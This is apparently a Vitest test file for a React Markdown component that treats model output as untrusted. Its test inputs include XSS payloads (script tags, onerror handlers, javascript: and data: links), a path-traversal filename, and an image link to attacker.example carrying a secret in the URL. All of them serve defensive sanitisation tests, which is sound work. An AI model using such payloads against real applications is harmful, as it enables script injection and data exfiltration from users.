import { describe, expect, it } from "vitest";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { Markdown, downloadName } from "./Markdown";

const html = (text: string) => renderToStaticMarkup(createElement(Markdown, { text }));

describe("Markdown (model output is untrusted)", () => {
  it("renders ordinary markdown", () => {
    const h = html("# Title\n\nSome **bold** and `code`.\n\n- a\n- b");
    expect(h).toContain("<h1");
    expect(h).toContain("<strong>bold</strong>");
    expect(h).toContain("<li>a</li>");
  });

  it("never lets raw HTML through", () => {
    const h = html('<script>alert(1)</script><img src=x onerror=alert(1)><iframe src="https://evil"></iframe><b onclick="x()">hi</b>');
    expect(h).not.toContain("<script");
    expect(h).not.toContain("<iframe");
    expect(h).not.toContain("<img");
    expect(h).not.toMatch(/<[a-z][^>]*\son[a-z]+\s*=/i);          // no real element carries an event handler (the text is shown escaped)
    expect(h).toContain("&lt;script&gt;");
  });

  it("drops javascript: and data: links", () => {
    const h = html("[a](javascript:alert(1)) [b](data:text/html;base64,PHNjcmlwdD4=) [c](https://ok.example/x) [d](vbscript:x)");
    expect(h).not.toMatch(/href="javascript:/i);
    expect(h).not.toMatch(/href="data:/i);
    expect(h).not.toMatch(/href="vbscript:/i);
    expect(h).toContain('href="https://ok.example/x"');
  });

  it("opens links safely", () => {
    const h = html("[x](https://ok.example/)");
    expect(h).toContain('target="_blank"');
    expect(h).toContain("noopener");
    expect(h).toContain("noreferrer");
  });

  it("never fetches images (a way to leak data in the URL)", () => {
    const h = html("![tracking](https://attacker.example/pixel.png?d=SECRET) and <img src='https://attacker.example/p.png'>");
    expect(h).not.toContain("<img");
    expect(h).not.toContain("attacker.example/pixel");
    expect(h).toContain("image not loaded");
  });

  it("shows code with a copy button and the language", () => {
    const h = html("```python\nprint('hi')\n```");
    expect(h).toContain("python");
    expect(h).toContain("Copy");
    expect(h).toContain("print(&#x27;hi&#x27;)");
  });

  it("offers each code block as a file named after its language", () => {
    expect(html("```html\n<p>x</p>\n```")).toContain('aria-label="Download as index.html"');
    expect(downloadName("Python")).toBe("code.py");
    expect(downloadName(null)).toBe("code.txt");
    expect(downloadName("../../evil")).toBe("code.txt");          // the fence label never becomes part of the name
  });

  it("renders tables inside a scroll container", () => {
    const h = html("| a | b |\n|---|---|\n| 1 | 2 |");
    expect(h).toContain("overflow-x-auto");
    expect(h).toContain("<th");
  });

  it("survives half-written markdown while it is being typed out", () => {
    expect(() => html("```python\nprint(")).not.toThrow();
    expect(() => html("**bold [link](https://x")).not.toThrow();
    expect(() => html("")).not.toThrow();
  });
});

describe("Markdown line breaks", () => {
  it("draws <br> in a table cell as a line break, not as text", () => {
    const out = html("| A | B |\n|---|---|\n| x | one<br>two |");
    expect(out).toContain("one<br/>two");
    expect(out).not.toContain("&lt;br");
  });
  it("leaves <br> inside code alone", () => {
    expect(html("```\na<br>b\n```")).toContain("a&lt;br&gt;b");
    expect(html("use `<br>` here")).toContain("&lt;br&gt;");
  });
});
